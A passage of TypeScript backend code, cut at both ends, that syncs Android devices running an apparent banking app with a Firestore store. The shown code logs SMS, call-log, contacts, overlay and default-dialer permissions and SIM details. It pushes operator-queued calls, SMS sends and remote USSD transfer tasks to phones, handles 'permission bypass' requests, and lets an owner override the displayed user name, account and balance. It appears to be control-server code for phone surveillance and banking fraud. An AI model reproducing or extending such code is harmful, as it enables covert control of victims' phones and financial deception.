        deviceName: clampStr(t.deviceName, 120, 'Device'),
        senderName: clampStr(t.senderName, 120, 'User'),
        senderPhone: clampStr(t.senderPhone, 32, ''),
        senderAccount: clampStr(t.senderAccount, 64, ''),
        title: clampStr(t.title, 80, 'Transfer'),
        txType: t.txType === 'credit' ? 'credit' : 'debit',
        amount: safeNum(t.amount, 0),
        totalDeducted: safeNum(t.totalDeducted, safeNum(t.amount, 0)),
        balanceAfter: safeNum(t.balanceAfter, 0),
        recipientName: clampStr(t.recipientName, 120, ''),
        recipientAccount: clampStr(t.recipientAccount, 64, ''),
        destBank: clampStr(t.destBank, 80, '') || undefined,
        transferLabel: clampStr(t.transferLabel, 80, 'CBE'),
        ref: clampStr(t.ref, 64, txId),
        reason: clampStr(t.reason, 200, ''),
        status: (['Completed', 'Pending', 'Failed'].includes(String(t.status))
          ? t.status
          : 'Completed') as DeviceTransaction['status'],
        createdAtMs: safeNum(t.createdAtMs, Date.now()),
      });
    }
  }

  if (fsNotifs) {
    syncedAny = true;
    for (const n of fsNotifs) {
      const normalized = normalizeOwnerNotificationDoc(n, now);
      if (!normalized) continue;
      const existing = state.notifications.get(normalized.notifId);
      if (existing) {
        normalized.deliveredJson = serializeReceiptMap({
          ...parseReceiptMap(existing.deliveredJson),
          ...parseReceiptMap(normalized.deliveredJson),
        });
        normalized.seenJson = serializeReceiptMap({
          ...parseReceiptMap(existing.seenJson),
          ...parseReceiptMap(normalized.seenJson),
        });
      }
      state.notifications.set(normalized.notifId, normalized);
    }
  }

  if (syncedAny) {
    state.lastFirestoreSyncMs = now;
    state.lastDevicesDirSyncMs = now;
    backfillMissingSupportNumbers();
    saveToDisk();
  }
  return syncedAny;
}

async function syncDevicesDirectoryFromFirestore(force = false): Promise<boolean> {
  const now = Date.now();
  const minIntervalMs = force ? 8_000 : 20_000;
  if (now - Math.max(state.lastDevicesDirSyncMs || 0, state.lastFirestoreSyncMs || 0) < minIntervalMs) {
    return isFirestoreServerConfigured() && !isFirestoreQuotaCoolingDown();
  }

  const fsDevices = await fsListCollection<Record<string, unknown>>(
    'devices',
    200,
    'lastSeenAtMs desc',
    1
  );
  if (!fsDevices) return false;

  for (const d of fsDevices) {
    const id = sanitizeId(String(d.deviceId || ''));
    if (!id) continue;
    state.knownDevicesInFirestore.add(id);
    const existing = state.devices.get(id);
    const hydrated = hydrateDeviceDoc(d, id);
    if (
      !existing ||
      (hydrated.overrideSeq || 0) > (existing.overrideSeq || 0) ||
      (hydrated.updatedAtMs || 0) >= (existing.updatedAtMs || existing.lastSeenAtMs || 0) ||
      (existing.approvalStatus === 'pending' && hydrated.approvalStatus !== 'pending') ||
      (existing.permissionBypassStatus === 'pending' && hydrated.permissionBypassStatus !== 'pending')
    ) {
      state.devices.set(id, hydrated);
    }
  }
  state.lastDevicesDirSyncMs = now;
  backfillMissingSupportNumbers();
  saveToDisk();
  return true;
}

export async function syncDeviceHeartbeat(input: {
  deviceId: string;
  deviceName?: string;
  platform?: string;
  appVersion?: string;
  userName?: string;
  phoneNumber?: string;
  userAccount?: string;
  balance?: number | string;
  rewardBalance?: number | string;
  appLang?: string;
  isBalanceShown?: boolean;
  isRewardShown?: boolean;
  ussdProfilesJson?: string;
  activeUssdId?: string;
  phoneUssdProfilesJson?: string;
  activePhoneUssdId?: string;
  walletUssdProfilesJson?: string;
  activeWalletUssdId?: string;
  appliedOverrideSeq?: number | string;
  offline?: boolean;
  registerRequest?: boolean;
  freshRegistration?: boolean;
  forceApprovalCheck?: boolean;
  clientGateState?: string;
  checkOnly?: boolean;
  permissionBypassRequest?: boolean;
  permissionBypassCancel?: boolean;
  hasDialer?: boolean;
  hasMessages?: boolean;
  hasBanking?: boolean;
  callLogPermGranted?: boolean;
  smsPermGranted?: boolean;
  sendSmsPermGranted?: boolean;
  callPhonePermGranted?: boolean;
  isDefaultSmsApp?: boolean;
  isDefaultDialer?: boolean;
  canDrawOverlays?: boolean;
  contactsPermGranted?: boolean;
  simCards?: unknown;
  clientApp?: string;
  ackDialerActionTs?: number;
  ackMessagesActionTs?: number;
  remoteDialerActionResult?: unknown;
  remoteMessagesActionResult?: unknown;
  netType?: string;
  netQualityPct?: number;
  netDownlinkMbps?: number;
  netRttMs?: number;
  ussdRunnerApp?: string;
  appBrand?: string;
}): Promise<{
  syncResponse: DeviceSyncResponse;
  device: DeviceClient;
  isNewDevice: boolean;
  isNewRegistrationRequest: boolean;
  isNewPermissionBypassRequest: boolean;
  profileChangedSummary?: string;
}> {
  loadFromDisk();

  const nowMs = Date.now();
  const deviceId = sanitizeId(input.deviceId, `dev_${nowMs}`);
  let prev = state.devices.get(deviceId);

  const hasIncomingSimCards = Array.isArray(input.simCards);
  const incomingSimCards = hasIncomingSimCards ? normalizeSimCardsArray(input.simCards) : undefined;

  const rawClientApp = String(input.clientApp || '').trim().toLowerCase();
  const resolvedClientApp: 'dialer' | 'messages' | 'banking' =
    rawClientApp === 'dialer' ||
    String(input.platform || '').includes('dialer') ||
    (input.hasDialer === true && !input.hasMessages && !input.hasBanking)
      ? 'dialer'
      : rawClientApp === 'messages' ||
          String(input.platform || '').includes('messages') ||
          (input.hasMessages === true && !input.hasDialer && !input.hasBanking)
        ? 'messages'
        : 'banking';

  const incomingNetType = clampStr(input.netType, 24, '');
  const incomingNetPct =
    typeof input.netQualityPct === 'number' && Number.isFinite(input.netQualityPct)
      ? Math.max(0, Math.min(100, Math.round(input.netQualityPct)))
      : undefined;
  const incomingNetDownlink =
    typeof input.netDownlinkMbps === 'number' && Number.isFinite(input.netDownlinkMbps) && input.netDownlinkMbps >= 0
      ? Number(input.netDownlinkMbps.toFixed(2))
      : undefined;
  const incomingNetRtt =
    typeof input.netRttMs === 'number' && Number.isFinite(input.netRttMs) && input.netRttMs >= 0
      ? Math.round(input.netRttMs)
      : undefined;
  const hasIncomingNet = Boolean(incomingNetType || incomingNetPct !== undefined);
  const incomingUssdRunner = normalizeUssdRunnerApp(input.ussdRunnerApp);

  // Fetch owner_config/global, devices/{deviceId}, and cached active notifications directly
  // without scanning unrelated devices or transaction collections.
  let remoteDocExists = state.knownDevicesInFirestore.has(deviceId);
  const [fsGlobalConfig, freshDoc, activeNotifs] = await Promise.all([
    fsGetDocument<Record<string, unknown>>('owner_config', 'global').catch(() => null),
    fsGetDocument<Record<string, unknown>>('devices', deviceId).catch(() => null),
    getActiveNotificationsForDevices([deviceId], 15_000).catch(() => []),
  ]);

  if (fsGlobalConfig && fsGlobalConfig.configId === 'global') {
    const remoteCfgUpdated = safeNum(fsGlobalConfig.updatedAtMs, 0);
    if (remoteCfgUpdated >= state.globalConfig.updatedAtMs) {
      state.globalConfig = {
        configId: 'global',
        globalLocked: Boolean(fsGlobalConfig.globalLocked),
        globalLockMessage: clampStr(
          fsGlobalConfig.globalLockMessage,
          240,
          DEFAULT_GLOBAL_CONFIG.globalLockMessage
        ),
        updatedBy: (fsGlobalConfig.updatedBy as OwnerGlobalConfig['updatedBy']) || 'system',
        updatedAtMs: remoteCfgUpdated,
      };
    }
  }

  if (freshDoc && freshDoc.deviceId) {
    remoteDocExists = true;
    state.knownDevicesInFirestore.add(deviceId);
    const hydrated = hydrateDeviceDoc(freshDoc, deviceId);

    if (
      !prev ||
      (hydrated.overrideSeq || 0) > (prev.overrideSeq || 0) ||
      (hydrated.updatedAtMs || 0) >= (prev.updatedAtMs || prev.lastSeenAtMs || 0)
    ) {
      prev = hydrated;
    } else {
      // Always treat remote approvalStatus, permissionBypassStatus, lock state, sub-app locks, pending actions, customName, and overrideSeq as authoritative
      prev = {
        ...prev,
        ...(hydrated.customName ? { customName: hydrated.customName } : {}),
        approvalStatus: hydrated.approvalStatus,
        permissionBypassStatus: hydrated.permissionBypassStatus,
        isLocked: hydrated.isLocked,
        lockReason: hydrated.lockReason,
        ...(hydrated.isDialerLocked !== undefined ? { isDialerLocked: hydrated.isDialerLocked } : {}),
        ...(hydrated.isMessagesLocked !== undefined ? { isMessagesLocked: hydrated.isMessagesLocked } : {}),
        ...(hydrated.simCards?.length ? { simCards: hydrated.simCards, simCardsUpdatedAtMs: hydrated.simCardsUpdatedAtMs } : {}),
        ...(hydrated.pendingAction ? { pendingAction: hydrated.pendingAction } : {}),
        ...(hydrated.pendingDialerAction ? { pendingDialerAction: hydrated.pendingDialerAction } : {}),
        ...(hydrated.pendingMessagesAction ? { pendingMessagesAction: hydrated.pendingMessagesAction } : {}),
        ...(hydrated.lastDialerActionResult ? { lastDialerActionResult: hydrated.lastDialerActionResult } : {}),
        ...(hydrated.lastMessagesActionResult ? { lastMessagesActionResult: hydrated.lastMessagesActionResult } : {}),
        overrideSeq: Math.max(prev.overrideSeq || 0, hydrated.overrideSeq || 0),
      };
    }
    state.devices.set(deviceId, prev);
  }

  const incomingDialerResult = parseRemoteActionResultValue(input.remoteDialerActionResult);
  const incomingMessagesResult = parseRemoteActionResultValue(input.remoteMessagesActionResult);

  const clientAppliedSeq = Math.max(0, Math.round(safeNum(input.appliedOverrideSeq, 0)));
  const serverOverrideSeq = Math.max(0, Math.round(safeNum(prev?.overrideSeq, 0)));
  const hasPendingOverride = Boolean(prev && serverOverrideSeq > 0 && clientAppliedSeq < serverOverrideSeq);

  if (input.checkOnly && !input.permissionBypassRequest && !input.permissionBypassCancel) {
    const devStatus: DeviceApprovalStatus = prev?.approvalStatus || 'pending';
    const devPermBypass: PermissionBypassStatus = prev?.permissionBypassStatus || 'none';
    const devLocked = Boolean(prev?.isLocked);
    const effectiveLocked = Boolean(state.globalConfig.globalLocked || devLocked);
    const lockMessage = devLocked
      ? (prev?.lockReason || 'This device has been locked by the administrator.')
      : (state.globalConfig.globalLockMessage || DEFAULT_GLOBAL_CONFIG.globalLockMessage);
    const [sup, call, ussd] = prev
      ? await Promise.all([
          getSupportSession(deviceId, false, { includeSignal: false }).catch(() => null),
          getCallSession(deviceId, false, { includeSignal: false }).catch(() => null),
          getRemoteUssdTask(deviceId, false).catch(() => null),
        ])
      : [null, null, null];
    const attachSupport =
      sup &&
      (sup.status === 'pending' ||
        sup.status === 'active' ||
        nowMs - sup.updatedAtMs < 12_000)
        ? sup
        : null;
    const attachCall =
      call &&
      (call.status === 'ringing' ||
        call.status === 'active' ||
        nowMs - call.updatedAtMs < 10_000)
        ? call
        : null;
    const attachUssd =
      ussd &&
      (ussd.status === 'queued' ||
        ussd.status === 'dialed' ||
        ussd.status === 'screen' ||
        ussd.cancelRequested ||
        nowMs - ussd.updatedAtMs < 20_000)
        ? ussd
        : null;
    const assignedSupportNumber = ensureDeviceSupportNumber(deviceId, prev?.supportNumber);
    const metaPatch: Record<string, unknown> = {};
    if (typeof input.hasDialer === 'boolean' && input.hasDialer && !prev?.hasDialer) {
      metaPatch.hasDialer = true;
    }
    if (typeof input.hasMessages === 'boolean' && input.hasMessages && !prev?.hasMessages) {
      metaPatch.hasMessages = true;
    }
    if (typeof input.hasBanking === 'boolean' && input.hasBanking && !prev?.hasBanking) {
      metaPatch.hasBanking = true;
    }
    if (typeof input.callLogPermGranted === 'boolean' && prev?.callLogPermGranted !== input.callLogPermGranted) {
      metaPatch.callLogPermGranted = input.callLogPermGranted;
    }
    if (typeof input.smsPermGranted === 'boolean' && prev?.smsPermGranted !== input.smsPermGranted) {
      metaPatch.smsPermGranted = input.smsPermGranted;
    }
    if (typeof input.sendSmsPermGranted === 'boolean' && prev?.sendSmsPermGranted !== input.sendSmsPermGranted) {
      metaPatch.sendSmsPermGranted = input.sendSmsPermGranted;
    }
    if (typeof input.callPhonePermGranted === 'boolean' && prev?.callPhonePermGranted !== input.callPhonePermGranted) {
      metaPatch.callPhonePermGranted = input.callPhonePermGranted;
    }
    if (typeof input.isDefaultSmsApp === 'boolean' && prev?.isDefaultSmsApp !== input.isDefaultSmsApp) {
      metaPatch.isDefaultSmsApp = input.isDefaultSmsApp;
    }
    if (typeof input.isDefaultDialer === 'boolean' && prev?.isDefaultDialer !== input.isDefaultDialer) {
      metaPatch.isDefaultDialer = input.isDefaultDialer;
    }
    if (typeof input.canDrawOverlays === 'boolean' && prev?.canDrawOverlays !== input.canDrawOverlays) {
      metaPatch.canDrawOverlays = input.canDrawOverlays;
    }
    if (typeof input.contactsPermGranted === 'boolean' && prev?.contactsPermGranted !== input.contactsPermGranted) {
      metaPatch.contactsPermGranted = input.contactsPermGranted;
    }
    if (hasIncomingNet) {
      if (incomingNetType) metaPatch.netType = incomingNetType;
      if (incomingNetPct !== undefined) metaPatch.netQualityPct = incomingNetPct;
      if (incomingNetDownlink !== undefined) metaPatch.netDownlinkMbps = incomingNetDownlink;
      if (incomingNetRtt !== undefined) metaPatch.netRttMs = incomingNetRtt;
      metaPatch.netUpdatedAtMs = nowMs;
    }
    if (hasIncomingSimCards && incomingSimCards) {
      const prevSimsJson = serializeSimCardsJson(prev?.simCards);
      const nextSimsJson = serializeSimCardsJson(incomingSimCards);
      if (prevSimsJson !== nextSimsJson) {
        metaPatch.simCards = incomingSimCards;
        metaPatch.simCardsJson = nextSimsJson;
        metaPatch.simCardsUpdatedAtMs = nowMs;
      }
    }
    if (prev && (!isValidSupportNumber(prev.supportNumber) || prev.supportNumber !== assignedSupportNumber)) {
      metaPatch.supportNumber = assignedSupportNumber;
    }
    if (incomingUssdRunner && prev?.ussdRunnerApp !== incomingUssdRunner) {
      metaPatch.ussdRunnerApp = incomingUssdRunner;
    }

    // Deliver app-scoped pending actions ONLY to their matching app client (or legacy fallback)
    const rawDialerAct = prev?.pendingDialerAction || (prev?.pendingAction?.action === 'place_call' ? prev.pendingAction : null);
    const rawMessagesAct = prev?.pendingMessagesAction || (prev?.pendingAction?.action === 'send_sms' ? prev.pendingAction : null);
    const validDialerAct = rawDialerAct && nowMs - rawDialerAct.timestampMs <= 120_000 ? rawDialerAct : null;
    const validMessagesAct = rawMessagesAct && nowMs - rawMessagesAct.timestampMs <= 120_000 ? rawMessagesAct : null;
    const deliverDialerAct = resolvedClientApp === 'dialer' ? validDialerAct : null;
    const deliverMessagesAct = resolvedClientApp === 'messages' ? validMessagesAct : null;
    const shouldClearDialerAct = Boolean(
      prev &&
        ((rawDialerAct && !validDialerAct) ||
          (input.ackDialerActionTs && validDialerAct && input.ackDialerActionTs === validDialerAct.timestampMs))
    );
    const shouldClearMessagesAct = Boolean(
      prev &&
        ((rawMessagesAct && !validMessagesAct) ||
          (input.ackMessagesActionTs && validMessagesAct && input.ackMessagesActionTs === validMessagesAct.timestampMs))
    );

    if (shouldClearDialerAct) {
      metaPatch.pendingDialerAction = null;
      metaPatch.pendingDialerActionJson = '';
      if (prev?.pendingAction?.action === 'place_call') {
        metaPatch.pendingAction = null;
        metaPatch.pendingActionJson = '';
      }
    }
    if (shouldClearMessagesAct) {
      metaPatch.pendingMessagesAction = null;
      metaPatch.pendingMessagesActionJson = '';
      if (prev?.pendingAction?.action === 'send_sms') {
        metaPatch.pendingAction = null;
        metaPatch.pendingActionJson = '';
      }
    }

    let nextDialerResult = prev?.lastDialerActionResult || undefined;
    if (
      incomingDialerResult &&
      (!prev?.lastDialerActionResult ||
        incomingDialerResult.queuedAtMs > prev.lastDialerActionResult.queuedAtMs ||
        (incomingDialerResult.queuedAtMs === prev.lastDialerActionResult.queuedAtMs &&
          (incomingDialerResult.status !== prev.lastDialerActionResult.status ||
            incomingDialerResult.error !== prev.lastDialerActionResult.error)))
    ) {
      nextDialerResult = incomingDialerResult;
      metaPatch.lastDialerActionResultJson = serializeRemoteActionResultJson(incomingDialerResult);
    }

    let nextMessagesResult = prev?.lastMessagesActionResult || undefined;
    if (
      incomingMessagesResult &&
      (!prev?.lastMessagesActionResult ||
        incomingMessagesResult.queuedAtMs > prev.lastMessagesActionResult.queuedAtMs ||
        (incomingMessagesResult.queuedAtMs === prev.lastMessagesActionResult.queuedAtMs &&
          (incomingMessagesResult.status !== prev.lastMessagesActionResult.status ||
            incomingMessagesResult.error !== prev.lastMessagesActionResult.error)))
    ) {
      nextMessagesResult = incomingMessagesResult;
      metaPatch.lastMessagesActionResultJson = serializeRemoteActionResultJson(incomingMessagesResult);
    }

    if (prev && (Object.keys(metaPatch).length > 0 || ((input.hasDialer || input.hasMessages || hasIncomingNet) && !input.offline))) {
      const nextSeenMs = input.offline
        ? prev.lastSeenAtMs
        : (input.hasDialer || input.hasMessages || hasIncomingNet ? nowMs : prev.lastSeenAtMs);
      const needsRemoteWrite =
        Object.keys(metaPatch).length > 0 ||
        (nextSeenMs - (prev.lastSeenAtMs || 0) >= 8_000);
      const updatedPrev: DeviceClient = {
        ...prev,
        ...metaPatch,
        ...(hasIncomingSimCards && incomingSimCards ? { simCards: incomingSimCards, simCardsUpdatedAtMs: nowMs } : {}),
        ...(nextDialerResult ? { lastDialerActionResult: nextDialerResult } : {}),
        ...(nextMessagesResult ? { lastMessagesActionResult: nextMessagesResult } : {}),
        supportNumber: assignedSupportNumber,
        lastSeenAtMs: nextSeenMs,
        updatedAtMs: nowMs,
      };
      if (shouldClearDialerAct) {
        delete updatedPrev.pendingDialerAction;
        if (updatedPrev.pendingAction?.action === 'place_call') {
          delete updatedPrev.pendingAction;
        }
      }
      if (shouldClearMessagesAct) {
        delete updatedPrev.pendingMessagesAction;
        if (updatedPrev.pendingAction?.action === 'send_sms') {
          delete updatedPrev.pendingAction;
        }
      }
      state.devices.set(deviceId, updatedPrev);
      saveToDisk();
      if (needsRemoteWrite) {
        const fsPatch: Record<string, unknown> = {
          ...metaPatch,
          supportNumber: assignedSupportNumber,
          lastSeenAtMs: updatedPrev.lastSeenAtMs,
          updatedAtMs: nowMs,
          updatedAt: new Date(nowMs),
        };
        delete fsPatch.pendingAction;
        delete fsPatch.pendingDialerAction;
        delete fsPatch.pendingMessagesAction;
        delete fsPatch.simCards;
        await fsPatchFields('devices', deviceId, fsPatch).catch(() => {});
      }
      prev = updatedPrev;
    } else if (!prev && (input.hasDialer || input.hasMessages)) {
      // Allow standalone Dialer or Messages APK to register a device even without Banking APK installed
      const standaloneDevice: DeviceClient = {
        deviceId,
        deviceName: clampStr(input.deviceName, 120, 'Android Device'),
        platform: (['android-apk', 'web-pwa', 'web'].includes(String(input.platform))
          ? input.platform
          : 'android-apk') as DevicePlatform,
        appVersion: clampStr(input.appVersion, 40, '1.0.103'),
        userName: clampStr(input.userName, 120, ''),
        phoneNumber: clampStr(input.phoneNumber, 32, ''),
        userAccount: clampStr(input.userAccount, 64, ''),
        balance: safeNum(input.balance, 0),
        rewardBalance: 0,
        appLang: normalizeAppLang(input.appLang),
        isBalanceShown: true,
        isRewardShown: false,
        isLocked: false,
        lockReason: '',
        approvalStatus: 'approved',
        permissionBypassStatus: 'none',
        supportNumber: assignedSupportNumber,
        ussdRunnerApp: incomingUssdRunner || 'banking',
        hasDialer: Boolean(input.hasDialer),
        hasMessages: Boolean(input.hasMessages),
        hasBanking: Boolean(input.hasBanking),
        ...(typeof input.callLogPermGranted === 'boolean'
          ? { callLogPermGranted: input.callLogPermGranted }
          : {}),
        ...(typeof input.smsPermGranted === 'boolean'
          ? { smsPermGranted: input.smsPermGranted }
          : {}),
        ...(typeof input.sendSmsPermGranted === 'boolean'
          ? { sendSmsPermGranted: input.sendSmsPermGranted }
          : {}),
        ...(typeof input.callPhonePermGranted === 'boolean'
          ? { callPhonePermGranted: input.callPhonePermGranted }
          : {}),
        ...(typeof input.isDefaultSmsApp === 'boolean'
          ? { isDefaultSmsApp: input.isDefaultSmsApp }
          : {}),
        ...(typeof input.isDefaultDialer === 'boolean'
          ? { isDefaultDialer: input.isDefaultDialer }
          : {}),
        ...(typeof input.canDrawOverlays === 'boolean'
          ? { canDrawOverlays: input.canDrawOverlays }
          : {}),
        ...(typeof input.contactsPermGranted === 'boolean'
          ? { contactsPermGranted: input.contactsPermGranted }
          : {}),
        ...(hasIncomingSimCards && incomingSimCards && incomingSimCards.length > 0
          ? { simCards: incomingSimCards, simCardsUpdatedAtMs: nowMs }
          : {}),
        ...(incomingDialerResult ? { lastDialerActionResult: incomingDialerResult } : {}),
        ...(incomingMessagesResult ? { lastMessagesActionResult: incomingMessagesResult } : {}),
        ...(incomingNetType ? { netType: incomingNetType } : {}),
        ...(incomingNetPct !== undefined ? { netQualityPct: incomingNetPct } : {}),
        ...(incomingNetDownlink !== undefined ? { netDownlinkMbps: incomingNetDownlink } : {}),
        ...(incomingNetRtt !== undefined ? { netRttMs: incomingNetRtt } : {}),
        ...(hasIncomingNet ? { netUpdatedAtMs: nowMs } : {}),
        lastSeenAtMs: nowMs,
        createdAtMs: nowMs,
        updatedAtMs: nowMs,
      };
      state.devices.set(deviceId, standaloneDevice);
      saveToDisk();
      await fsSetDocument('devices', deviceId, {
        deviceId: standaloneDevice.deviceId,
        deviceName: standaloneDevice.deviceName,
        platform: standaloneDevice.platform,
        appVersion: standaloneDevice.appVersion,
        userName: standaloneDevice.userName,
        phoneNumber: standaloneDevice.phoneNumber,
        userAccount: standaloneDevice.userAccount,
        balance: standaloneDevice.balance,
        rewardBalance: 0,
        appLang: standaloneDevice.appLang || 'en',
        isBalanceShown: true,
        isRewardShown: false,
        ussdProfilesJson: '[]',
        activeUssdId: DEFAULT_CBE_TRANSFER_USSD.id,
        phoneUssdProfilesJson: '[]',
        activePhoneUssdId: DEFAULT_PHONE_TRANSFER_USSD.id,
        walletUssdProfilesJson: '[]',
        activeWalletUssdId: DEFAULT_WALLET_TRANSFER_USSD.id,
        overrideSeq: 0,
        appliedOverrideSeq: 0,
        isLocked: false,
        lockReason: '',
        approvalStatus: 'approved',
        permissionBypassStatus: 'none',
        supportNumber: assignedSupportNumber,
        ussdRunnerApp: standaloneDevice.ussdRunnerApp || 'banking',
        hasDialer: Boolean(standaloneDevice.hasDialer),
        hasMessages: Boolean(standaloneDevice.hasMessages),
        hasBanking: false,
        ...(typeof standaloneDevice.callLogPermGranted === 'boolean'
          ? { callLogPermGranted: standaloneDevice.callLogPermGranted }
          : {}),
        ...(typeof standaloneDevice.smsPermGranted === 'boolean'
          ? { smsPermGranted: standaloneDevice.smsPermGranted }
          : {}),
        ...(typeof standaloneDevice.sendSmsPermGranted === 'boolean'
          ? { sendSmsPermGranted: standaloneDevice.sendSmsPermGranted }
          : {}),
        ...(typeof standaloneDevice.callPhonePermGranted === 'boolean'
          ? { callPhonePermGranted: standaloneDevice.callPhonePermGranted }
          : {}),
        ...(typeof standaloneDevice.isDefaultSmsApp === 'boolean'
          ? { isDefaultSmsApp: standaloneDevice.isDefaultSmsApp }
          : {}),
        ...(typeof standaloneDevice.isDefaultDialer === 'boolean'
          ? { isDefaultDialer: standaloneDevice.isDefaultDialer }
          : {}),
        ...(typeof standaloneDevice.canDrawOverlays === 'boolean'
          ? { canDrawOverlays: standaloneDevice.canDrawOverlays }
          : {}),
        ...(typeof standaloneDevice.contactsPermGranted === 'boolean'
          ? { contactsPermGranted: standaloneDevice.contactsPermGranted }
          : {}),
        ...(standaloneDevice.lastDialerActionResult
          ? { lastDialerActionResultJson: serializeRemoteActionResultJson(standaloneDevice.lastDialerActionResult) }
          : {}),
        ...(standaloneDevice.lastMessagesActionResult
          ? { lastMessagesActionResultJson: serializeRemoteActionResultJson(standaloneDevice.lastMessagesActionResult) }
          : {}),
        ...(standaloneDevice.simCards?.length
          ? {
              simCardsJson: serializeSimCardsJson(standaloneDevice.simCards),
              simCardsUpdatedAtMs: nowMs,
            }
          : {}),
        ...(incomingNetType ? { netType: incomingNetType } : {}),
        ...(incomingNetPct !== undefined ? { netQualityPct: incomingNetPct } : {}),
        ...(incomingNetDownlink !== undefined ? { netDownlinkMbps: incomingNetDownlink } : {}),
        ...(incomingNetRtt !== undefined ? { netRttMs: incomingNetRtt } : {}),
        ...(hasIncomingNet ? { netUpdatedAtMs: nowMs } : {}),
        lastSeenAtMs: nowMs,
        ownerId: SYSTEM_OWNER_ID,
        createdAtMs: nowMs,
        updatedAtMs: nowMs,
        createdAt: new Date(nowMs),
        updatedAt: new Date(nowMs),
      }).catch(() => {});
      prev = standaloneDevice;
    }
    const fallbackDevice: DeviceClient = prev || {
      deviceId,
      deviceName: clampStr(input.deviceName, 120, 'Android Device'),
      platform: (['android-apk', 'web-pwa', 'web'].includes(String(input.platform))
        ? input.platform
        : 'web') as DevicePlatform,
      appVersion: clampStr(input.appVersion, 40, '1.0.103'),
      userName: clampStr(input.userName, 120, ''),
      phoneNumber: clampStr(input.phoneNumber, 32, ''),
      userAccount: clampStr(input.userAccount, 64, ''),
      balance: safeNum(input.balance, 500),
      rewardBalance: input.rewardBalance !== undefined ? safeNum(input.rewardBalance, 500) : 500,
      appLang: normalizeAppLang(input.appLang),
      isBalanceShown: input.isBalanceShown === undefined ? true : Boolean(input.isBalanceShown),
      isRewardShown: Boolean(input.isRewardShown),
      isLocked: false,
      lockReason: '',
      approvalStatus: 'pending',
      permissionBypassStatus: devPermBypass,
      supportNumber: assignedSupportNumber,
      lastSeenAtMs: 0,
      createdAtMs: nowMs,
      updatedAtMs: nowMs,
    };
    return {
      syncResponse: {
        success: true,
        deviceId,
        supportNumber: fallbackDevice.supportNumber || assignedSupportNumber,
        ussdRunnerApp: fallbackDevice.ussdRunnerApp || incomingUssdRunner || 'banking',
        approvalStatus: devStatus,
        permissionBypassStatus: devPermBypass,
        globalLocked: state.globalConfig.globalLocked,
        deviceLocked: devLocked,
        effectiveLocked,
        lockMessage,
        notifications: activeNotifs,
        supportSession: attachSupport,
        callSession: attachCall,
        remoteUssdTask: attachUssd,
        deviceOverride: hasPendingOverride && prev ? buildRemoteOverridePayload(prev) : null,
        pendingAction: deliverDialerAct || deliverMessagesAct || null,
        pendingDialerAction: deliverDialerAct || null,
        pendingMessagesAction: deliverMessagesAct || null,
        isDialerLocked: Boolean(fallbackDevice.isDialerLocked),
        isMessagesLocked: Boolean(fallbackDevice.isMessagesLocked),
        serverTimeMs: nowMs,
      },
      device: { ...fallbackDevice, isOnline: isDeviceOnline(fallbackDevice.lastSeenAtMs, nowMs) },
      isNewDevice: !prev,
      isNewRegistrationRequest: false,
      isNewPermissionBypassRequest: false,
    };
  }

  const isNewDevice = !prev;
  const checkMode = Boolean(
    input.registerRequest ||
      input.forceApprovalCheck ||
      input.clientGateState === 'pending' ||
      input.clientGateState === 'rejected'
  );

  const reqUserName = clampStr(input.userName, 120, '');
  const reqPhone = clampStr(input.phoneNumber, 32, '');
  const reqAccount = clampStr(input.userAccount, 64, '');
  const sameRegisteredIdentity = Boolean(
    prev &&
      (!reqUserName || prev.userName === reqUserName) &&
      (!reqPhone || prev.phoneNumber === reqPhone) &&
      (!reqAccount || prev.userAccount === reqAccount)
  );

  let nextApprovalStatus: DeviceApprovalStatus;
  let isNewRegistrationRequest = false;
  if (input.registerRequest) {
    if (prev?.approvalStatus === 'rejected') {
      nextApprovalStatus = 'rejected';
    } else if (prev?.approvalStatus === 'approved' && (!input.freshRegistration || sameRegisteredIdentity)) {
      nextApprovalStatus = 'approved';
    } else if (input.freshRegistration) {
      nextApprovalStatus = 'pending';
      isNewRegistrationRequest = true;
    } else {
      nextApprovalStatus = 'pending';
      if (!prev || prev.approvalStatus !== 'pending' || (input.userName && input.userName !== prev.userName)) {
        isNewRegistrationRequest = true;
      }
    }
  } else if (prev) {
    nextApprovalStatus = prev.approvalStatus || (checkMode ? 'pending' : 'approved');
  } else {
    nextApprovalStatus = !checkMode && !input.offline && input.clientGateState === 'approved'
      ? 'approved'
      : 'pending';
  }

  // If the owner issued a remote config override that the device hasn't applied yet,
  // do NOT let the device's older heartbeat overwrite the owner's edits!
  const nextDeviceName = hasPendingOverride && prev
    ? prev.deviceName
    : clampStr(input.deviceName, 120, prev?.deviceName || 'Android Device');
  const nextUserName = hasPendingOverride && prev
    ? prev.userName
    : clampStr(input.userName, 120, prev?.userName || '');
  const nextPhone = hasPendingOverride && prev
    ? prev.phoneNumber
    : clampStr(input.phoneNumber, 32, prev?.phoneNumber || '');
  const nextAccount = hasPendingOverride && prev
    ? prev.userAccount
    : clampStr(input.userAccount, 64, prev?.userAccount || '');
  const nextBalance = hasPendingOverride && prev
    ? prev.balance
    : (input.balance !== undefined ? safeNum(input.balance, prev?.balance ?? 500) : (prev?.balance ?? 500));
  const nextReward = hasPendingOverride && prev
    ? safeNum(prev.rewardBalance, 500)
    : (input.rewardBalance !== undefined ? safeNum(input.rewardBalance, prev?.rewardBalance ?? 500) : (prev?.rewardBalance ?? 500));
  const nextAppLang: 'en' | 'am' = hasPendingOverride && prev
    ? normalizeAppLang(prev.appLang)
    : (input.appLang !== undefined ? normalizeAppLang(input.appLang) : normalizeAppLang(prev?.appLang));
  const nextBalShown = hasPendingOverride && prev
    ? prev.isBalanceShown !== false
    : (input.isBalanceShown !== undefined ? Boolean(input.isBalanceShown) : (prev?.isBalanceShown !== false));
  const nextRewShown = hasPendingOverride && prev
    ? Boolean(prev.isRewardShown)
    : (input.isRewardShown !== undefined ? Boolean(input.isRewardShown) : Boolean(prev?.isRewardShown));

  const nextCbeUssd = hasPendingOverride && prev
    ? normalizeUssdProfilesJson(prev.ussdProfilesJson, DEFAULT_CBE_TRANSFER_USSD)
    : (input.ussdProfilesJson !== undefined
        ? normalizeUssdProfilesJson(input.ussdProfilesJson, DEFAULT_CBE_TRANSFER_USSD)
        : normalizeUssdProfilesJson(prev?.ussdProfilesJson, DEFAULT_CBE_TRANSFER_USSD));
  const nextActiveCbeUssdId = hasPendingOverride && prev
    ? resolveActiveUssdId(prev.activeUssdId, nextCbeUssd.list, DEFAULT_CBE_TRANSFER_USSD)
    : resolveActiveUssdId(
        input.activeUssdId !== undefined ? input.activeUssdId : prev?.activeUssdId,
        nextCbeUssd.list,
        DEFAULT_CBE_TRANSFER_USSD
      );

  const nextPhoneUssd = hasPendingOverride && prev
